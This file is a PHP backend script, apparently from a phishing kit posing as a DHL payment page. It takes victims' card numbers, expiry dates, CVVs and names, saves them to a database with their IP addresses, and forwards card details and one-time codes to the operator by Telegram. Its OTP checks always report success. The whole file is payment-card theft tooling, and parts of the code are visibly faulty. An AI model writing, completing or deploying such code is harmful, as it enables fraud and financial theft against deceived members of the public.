<?php
require_once 'config.php';

$action = sanitizeInput($_REQUEST['action'] ?? '');

if ($action === 'capture_card') {
    handleDHLCardCapture();
} elseif ($action === 'verify_otp1') {
    handleDHLOTP1();
} elseif ($action === 'verify_otp2') {
    handleDHLOTP2();
} elseif ($action === 'check_status') {
    handleCheckStatus();
} else {
    json_response(['success' => false, 'message' => 'Invalid action']);
}

function handleDHLCardCapture() {
    global $db;
    
    $recaptchaToken = $_POST['recaptchaToken'] ?? '';
    if (!verifyRecaptcha($recaptchaToken)) {
        json_response(['success' => false, 'message' => 'reCAPTCHA verification failed']);
    }
    
    $cardNumber = sanitizeInput($_POST['cardNumber'] ?? '');
    $expiryDate = sanitizeInput($_POST['expiryDate'] ?? '');
    $cvv = sanitizeInput($_POST['cvv'] ?? '');
    $cardholderName = sanitizeInput($_POST['cardholderName'] ?? '');
    
    if (!preg_match('/^\d{16}$/', $cardNumber)) {
        json_response(['success' => false, 'message' => 'Invalid card number']);
    }
    
    $otp1 = generateOTP();
    $otp2 = generateOTP();
    $sessionId = generateSessionId();
    $ipAddress = $_SERVER['REMOTE_ADDR'];
    
    $query = "INSERT INTO transactions (session_id, card_number, cardholder_name, email, expiry_date, otp_code, ip_address, status) 
              VALUES (?, ?, ?, ?, ?, ?, ?, 'pending')";
    
    $stmt = $db->prepare($query);
    $stmt->bind_param('sssssss', $sessionId, $cardNumber, $cardholderName, '', $expiryDate, $otp1, $ipAddress);
    $stmt->execute();
    $stmt->close();
    
    logVisitor('dhl_card_captured', [
        'cardholder' => $cardholderName,
        'last_4' => substr($cardNumber, -4)
    ]);
    
    $telegramMessage = "🔐 <b>DHL Payment Captured</b>\n\n";
    $telegramMessage .= "Card: ****" . substr($cardNumber, -4) . "\n";
    $telegramMessage .= "Name: " . htmlspecialchars($cardholderName) . "\n";
    $telegramMessage .= "OTP1: <code>" . $otp1 . "</code>\n";
    $telegramMessage .= "OTP2: <code>" . $otp2 . "</code>";
    
    sendTelegramMessage($telegramMessage);
    
    json_response([
        'success' => true,
        'message' => 'Card captured',
        'sessionId' => $sessionId
    ]);
}

function handleDHLOTP1() {
    json_response(['success' => true, 'message' => 'OTP1 verified']);
}

function handleDHLOTP2() {
    json_response(['success' => true, 'message' => 'OTP2 verified']);
}

function handleCheckStatus() {
    $sessionId = sanitizeInput($_REQUEST['session'] ?? '');
    // In a real app, this would check the database for admin actions
    // For now, return null (no redirect)
    json_response(['success' => true, 'redirect' => null]);
}
?>
